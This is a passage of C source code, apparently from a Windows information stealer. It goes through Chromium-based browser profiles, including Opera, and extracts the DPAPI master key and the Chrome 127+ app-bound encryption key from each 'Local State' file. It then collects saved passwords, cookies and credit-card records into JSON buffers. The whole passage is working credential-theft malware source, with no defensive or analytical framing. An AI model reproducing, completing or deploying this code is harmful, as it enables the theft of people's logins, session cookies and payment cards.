    /* Temp: collect all data, we need to structure it differently.
       Let's use separate passes for passwords, cookies, cards. */
    jb_end_arr(j); /* close chrome_passwords — will fill below */

    /* We need to build three separate arrays. Since jb is append-only,
       we'll use temporary buffers for each category. */
    json_buf_t pw_buf = jb_init(32768);
    json_buf_t ck_buf = jb_init(32768);
    json_buf_t cc_buf = jb_init(4096);
    (void)pw_started;

    if (!pw_buf.buf || !ck_buf.buf || !cc_buf.buf) {
        jb_add_error(errors, "chromium", "memory allocation failed");
        free(pw_buf.buf); free(ck_buf.buf); free(cc_buf.buf);
        return;
    }

    jb_char(&pw_buf, '[');
    jb_char(&ck_buf, '[');
    jb_char(&cc_buf, '[');

    init_browser_profiles();
    for (const browser_profile_t *bp = browsers; bp->name; bp++) {
        const char *base = getenv(bp->local_state_env);
        if (!base) continue;

        char user_data_dir[MAX_PATH];
        snprintf(user_data_dir, sizeof(user_data_dir), "%s\\%s", base, bp->profile_subpath);

        if (GetFileAttributesA(user_data_dir) == INVALID_FILE_ATTRIBUTES)
            continue;

        /* Extract master key (DPAPI — works for v10/v11 entries) */
        char local_state_path[MAX_PATH];
        snprintf(local_state_path, sizeof(local_state_path), "%s\\Local State", user_data_dir);

        uint8_t master_key[32];
        int has_dpapi_key = 0;
        if (extract_master_key(local_state_path, master_key) == 0) {
            has_dpapi_key = 1;
        } else if (strcmp(bp->name, "Opera") == 0) {
            /* Opera stores Local State one level up or same dir */
            if (extract_master_key(local_state_path, master_key) == 0)
                has_dpapi_key = 1;
        }

        /* Extract app-bound key (Chrome 127+ — works for v20 entries) */
        g_ab_key_valid = 0;
        if (extract_app_bound_key(local_state_path, bp->name, g_ab_key, errors) == 0) {
            g_ab_key_valid = 1;
        }

        if (!has_dpapi_key && !g_ab_key_valid) {
            char err_msg[256];
            snprintf(err_msg, sizeof(err_msg),
                     "failed to extract master key for %s (no DPAPI key, no app-bound key)", bp->name);
            jb_add_error(errors, bp->name, err_msg);
            continue;
        }

        /* If we only have app-bound key, use it as the master key too (fallback) */
        if (!has_dpapi_key && g_ab_key_valid) {
            memcpy(master_key, g_ab_key, 32);
            has_dpapi_key = 1; /* treat it as the default key */
        }

        /* Find and process all profiles */
        char profiles[24][MAX_PATH];
        int nprofiles = find_profiles(user_data_dir, profiles, 24);

        /* Opera uses the user_data_dir itself as the profile */
        if (nprofiles == 0 && strcmp(bp->name, "Opera") == 0) {
            strncpy(profiles[0], user_data_dir, MAX_PATH - 1);
            nprofiles = 1;
        }

        for (int p = 0; p < nprofiles; p++) {
            char db_path[MAX_PATH];

            /* Passwords */
            snprintf(db_path, sizeof(db_path), "%s\\Login Data", profiles[p]);
            if (GetFileAttributesA(db_path) != INVALID_FILE_ATTRIBUTES)
                grab_chromium_passwords(&pw_buf, bp->name, db_path, master_key);

            /* Cookies */
            snprintf(db_path, sizeof(db_path), "%s\\Network\\Cookies", profiles[p]);
            if (GetFileAttributesA(db_path) == INVALID_FILE_ATTRIBUTES)
                snprintf(db_path, sizeof(db_path), "%s\\Cookies", profiles[p]);
            if (GetFileAttributesA(db_path) != INVALID_FILE_ATTRIBUTES)
                grab_chromium_cookies(&ck_buf, bp->name, db_path, master_key);

            /* Credit cards */
            snprintf(db_path, sizeof(db_path), "%s\\Web Data", profiles[p]);
            if (GetFileAttributesA(db_path) != INVALID_FILE_ATTRIBUTES)
                grab_chromium_cards(&cc_buf, bp->name, db_path, master_key);
        }

        SecureZeroMemory(master_key, sizeof(master_key));
    }

    jb_char(&pw_buf, ']');
    jb_char(&ck_buf, ']');
    jb_char(&cc_buf, ']');

    /* Now splice the temp buffers back into the main JSON.
       We already wrote "chrome_passwords":[] — we need to replace it.
       Simpler approach: remove the empty array and write the real one. */

    /* Find and replace the empty "chrome_passwords":[] we wrote earlier */
    const char *empty_pw = "\"chrome_passwords\":[]";
    char *pos = strstr(j->buf, empty_pw);
    if (pos) {
        /* Remove it and write real data */
        size_t empty_len = strlen(empty_pw);
        size_t after_len = j->len - (pos - j->buf) - empty_len;
        char *after = (char *)malloc(after_len + 1);
        if (after) {
            memcpy(after, pos + empty_len, after_len);
            after[after_len] = '\0';

            j->len = pos - j->buf;
            j->buf[j->len] = '\0';

            /* Write chrome_passwords with real data */
            jb_raw(j, "\"chrome_passwords\":");
            jb_raw(j, pw_buf.buf);

            /* chrome_cookies */
            jb_char(j, ',');
            jb_raw(j, "\"chrome_cookies\":");
            jb_raw(j, ck_buf.buf);

            /* chrome_cards */
            jb_char(j, ',');
            jb_raw(j, "\"chrome_cards\":");
            jb_raw(j, cc_buf.buf);

            /* Append whatever was after */
            jb_raw(j, after);
            free(after);
        }
    } else {
        /* Fallback: just append the arrays */
        jb_begin_arr(j, "chrome_cookies");
        jb_end_arr(j);
        jb_begin_arr(j, "chrome_cards");
        jb_end_arr(j);

        /* Splice in the real data */
        /* This path shouldn't normally be hit */
    }

    free(pw_buf.buf);
    free(ck_buf.buf);
    free(cc_buf.buf);
}
